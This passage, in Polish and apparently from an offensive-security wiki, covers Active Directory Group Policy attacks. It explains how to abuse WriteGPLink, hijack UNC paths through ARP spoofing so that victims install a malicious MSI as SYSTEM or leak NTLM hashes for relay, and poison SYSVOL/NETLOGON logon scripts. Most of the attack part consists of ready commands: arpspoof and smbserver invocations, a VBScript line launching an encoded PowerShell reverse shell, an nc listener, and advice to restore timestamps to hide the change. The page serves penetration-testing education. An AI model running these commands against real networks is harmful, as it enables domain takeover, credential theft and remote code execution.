W powłoce uruchomionej jako SYSTEM **na podrzędnym kontrolerze domeny** wskaż ten sam kontroler dla polecenia `New-GPLink`, używając `-Server`. Bez tego nadpisania polecenie cmdlet może połączyć się z innym kontrolerem, na którym lokalny identyfikator SID SYSTEM podrzędnego kontrolera domeny nie zapewnia uprawnień do zapisu w witrynie. Podaj `-Domain`, aby polecenie cmdlet wyszukało GPO w domenie podrzędnej.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Poczekaj na replikację partycji Configuration i odświeżenie zasad, a następnie zweryfikuj **zasady wynikowe na docelowym kontrolerze domeny**, a nie tylko wartość `gPLink`. Ścieżka nie zadziała, jeśli cel nie ma dostępu do obiektu GPO domeny podrzędnej lub podlega filtrowaniu. Informacje o granicy zaufania znajdziesz w artykule [eskalacja uprawnień w lesie](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + przejęcie ścieżki UNC (ARP spoofing)

Uprawnienie `WriteGPLink` do jednostki organizacyjnej lub domeny pozwala zmodyfikować atrybut `gPLink` kontenera docelowego i **wymusić zastosowanie istniejącego obiektu GPO** bez edytowania samego obiektu GPO. Staje się to interesujące, gdy połączony obiekt GPO odwołuje się już do zdalnych zasobów przez **ścieżki UNC** (`\\HOST\share\...`), ponieważ uwierzytelnieni użytkownicy mogą odczytywać **SYSVOL** i szukać offline zasad, które można ponownie wykorzystać.<sup>[[11]](#references)</sup>

Ogólny przebieg:

1. Użyj BloodHound, aby znaleźć podmiot zabezpieczeń z uprawnieniem `WriteGPLink` do jednostki organizacyjnej i wyliczyć komputery/użytkowników w tej jednostce.
2. Sklonuj `SYSVOL` w trybie tylko do odczytu i przeanalizuj obiekty GPO w poszukiwaniu **instalacji oprogramowania**, **mapowań dysków** (`Drives.xml`) oraz **skryptów logowania/uruchamiania** odwołujących się do ścieżek UNC.
3. Preferuj zasady wskazujące na **bezpośrednią nazwę hosta** (na przykład `\\DC02\share\pkg.msi`) zamiast ścieżek DFS/przestrzeni nazw domeny, ponieważ ścieżki oparte na nazwie hosta łatwiej przekierować za pomocą spoofingu L2.
4. Dodaj identyfikator GUID wybranego obiektu GPO do atrybutu `gPLink` docelowej jednostki organizacyjnej, aby komputer ofiary przetworzył tę istniejącą już zasadę.
5. W tej samej domenie rozgłoszeniowej przeprowadź spoofing ARP hosta UNC i lokalnie przypisz jego adres IP (`ip addr add <target_ip>/32 dev <iface>`), aby ruch SMB ofiary docierał do Twojego hosta.
6. Udostępnij oczekiwaną ścieżkę/nazwę pliku na serwerze SMB atakującego (na przykład `smbserver.py`) i poczekaj na standardowe przetworzenie zasad.

Przykład gromadzenia danych z `SYSVOL` i korelowania obiektów GPO:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Połącz istniejący obiekt GPO z docelową jednostką organizacyjną:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Przejęcie ścieżki UNC instalacji oprogramowania -> SYSTEM

Jeśli połączony obiekt GPO wdraża plik MSI ze ścieżki UNC, klient pobierze go podczas **uruchamiania komputera** i zainstaluje jako **`NT AUTHORITY\SYSTEM`**. Podszywając się pod wskazany host i udostępniając złośliwy plik MSI pod **tą samą nazwą udziału/ścieżką/pliku**, możesz wykorzystać `WriteGPLink` do wykonania kodu jako SYSTEM **bez modyfikowania SYSVOL**.

Ważne ograniczenia:

- **Liczy się czas**: nowe łącze zostanie uwzględnione przy odświeżeniu zasad (zwykle po około 90 minutach), ale **instalacja oprogramowania** zazwyczaj uruchamia się przy **ponownym uruchomieniu**.
- Instalator Windows zwykle śledzi wdrożenie za pomocą **`ProductCode`** pakietu. Jeśli produkt jest już zainstalowany, wdrożenie może zostać pominięte.
- Aby uniknąć odrzucenia przez instalator, zmodyfikuj nieautoryzowany plik MSI, tak aby jego **`ProductCode`** i **`PackageCode`** były zgodne z oczekiwanym przez obiekt GPO legalnym pakietem.
- Stare pliki reklamowe `.aas` mogą pozostać w `SYSVOL`, więc przed poleganiem na wdrożeniu sprawdź, czy nadal wygląda ono na aktywne.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Przejęcie ścieżki UNC mapowania dysku -> przechwycenie NTLM / przekazanie WebDAV

Mapowania dysków GPP w pliku `Drives.xml` powodują, że użytkownicy uwierzytelniają się wobec skonfigurowanej ścieżki UNC podczas logowania lub ponownego nawiązywania połączenia. Jeśli podszyjesz się pod wskazany host, możesz przechwycić **NetNTLMv2**. Jeśli celowo doprowadzisz do niepowodzenia SMB, Windows może ponowić próbę przez **WebDAV**, wysyłając **NTLM przez HTTP**, co znacznie ułatwia przekazywanie uwierzytelnienia do **LDAP(S)**, **AD CS** lub **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Przejęcie ścieżki UNC skryptu logowania/uruchamiania

Ten sam schemat dotyczy skryptów hostowanych w UNC, znalezionych w `SYSVOL`:

- **Skrypty logowania** są zwykle wykonywane w kontekście **użytkownika** .
- **Skrypty uruchamiania** są zwykle wykonywane w kontekście **komputera / SYSTEM** .

Jeśli ścieżka skryptu wskazuje nazwę hosta, pod którą można się podszyć, przekieruj host UNC i udostępnij zastępczą zawartość skryptu w oczekiwanej lokalizacji.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Zatruwanie skryptów logowania SYSVOL/NETLOGON

Zapisywalne ścieżki w `\\<dc>\SYSVOL\<domain>\scripts\` lub `\\<dc>\NETLOGON\` umożliwiają modyfikowanie skryptów logowania wykonywanych podczas logowania użytkownika za pośrednictwem GPO. Pozwala to na wykonanie kodu w kontekście zabezpieczeń logujących się użytkowników.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Znajdowanie skryptów logowania
- Sprawdź atrybuty użytkownika pod kątem skonfigurowanego skryptu logowania:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Przeszukaj udziały domenowe, aby znaleźć skróty lub odwołania do skryptów:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Przeanalizuj pliki `.lnk`, aby ustalić cele prowadzące do SYSVOL/NETLOGON (przydatna sztuczka w DFIR oraz dla atakujących bez bezpośredniego dostępu do GPO):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound wyświetla atrybut skryptu logowania obiektu użytkownika `scriptPath`, jeśli jest ustawiony. Skrypty logowania skonfigurowane w GPO są osobnym odwołaniem do zasad, więc sprawdź również właściwe GPO.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Weryfikacja dostępu do zapisu (nie ufaj liście udziałów)
Zautomatyzowane narzędzia mogą wskazywać SYSVOL/NETLOGON jako tylko do odczytu, nawet jeśli konkretny skrypt ma inne uprawnienia NTFS. Zacznij od sprawdzenia tego pliku i jego katalogu nadrzędnego w trybie tylko do odczytu; odpowiadające wpisy ACE Allow nadal mogą wskazywać na możliwość zapisu, ponieważ znaczenie mają efektywne uprawnienia SMB i NTFS, wpisy ACE Deny oraz bieżący token:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Autoryzowany test zapisu powinien dotyczyć konkretnego celu i być odwracalny; należy wcześniej wykonać kopię zapasową oryginalnego skryptu, a następnie go przywrócić. Nie nadpisuj działającego skryptu logowania tylko po to, by sprawdzić dostęp; udany zapis może uruchomić kod podczas kolejnego logowania użytkownika.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Zatruwanie skryptu logowania VBScript w celu zdalnego wykonania kodu
Dodaj polecenie uruchamiające odwrotną powłokę PowerShell (wygeneruj je na revshells.com) i zachowaj oryginalną logikę, aby nie zakłócić działania firmy:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Nasłuchuj na swoim hoście i poczekaj na kolejne interaktywne logowanie:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- Kod jest wykonywany z tokenem logującego się użytkownika (nie SYSTEM). Zakres obejmuje łącze GPO (OU, lokację, domenę) stosujące ten skrypt.
- Po użyciu przywróć oryginalną zawartość i znaczniki czasu.


## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Nadużywanie list kontroli dostępu (ACL/ACE) w Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Konta uprzywilejowane i uprawnienia tokenów](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – aktualizacja ścieżek ataków ACL](https://wald0.com/?p=112)
- [4] [Wyliczenie ActiveDirectoryRights - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Eskalacja uprawnień za pomocą list ACL w Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Skanowanie uprawnień Active Directory i kont uprzywilejowanych](https://adsecurity.org/?p=3658)
- [7] [Konstruktor ActiveDirectoryAccessRule - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – operacje na atrybutach AD/UAC z systemu Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (członkostwo w grupie)](https://www.samba.org/)
- [10] [HTB Puppy: nadużywanie list ACL w AD, łamanie Argon2 KeePassXC i deszyfrowanie DPAPI w celu uzyskania uprawnień administratora kontrolera domeny](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP Around and Find Out: przejmowanie ścieżek UNC w GPO w celu wykonania kodu i przekazywania NTLM](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: wykorzystywanie obiektów GPO w Active Directory przez przekazywanie NTLM i nie tylko](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU się dobrze bawi? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: wykorzystywanie ukrytych jednostek organizacyjnych jako wektorów ataków na listy ACL w Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Symulowanie legalnych usług Active Directory w sieci: przypadek wykorzystania GPO](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — przemieszczanie się między jednostkami OU i nadużywanie dziedziczonych list ACL](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [Filtrowanie SID jako granica bezpieczeństwa między domenami? (część 4) - atak na lokację za pomocą GPO](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Ukryte lokacje: enumerowanie lokacji Active Directory i atakowanie ich](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Zakres zasad grupy w systemie Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
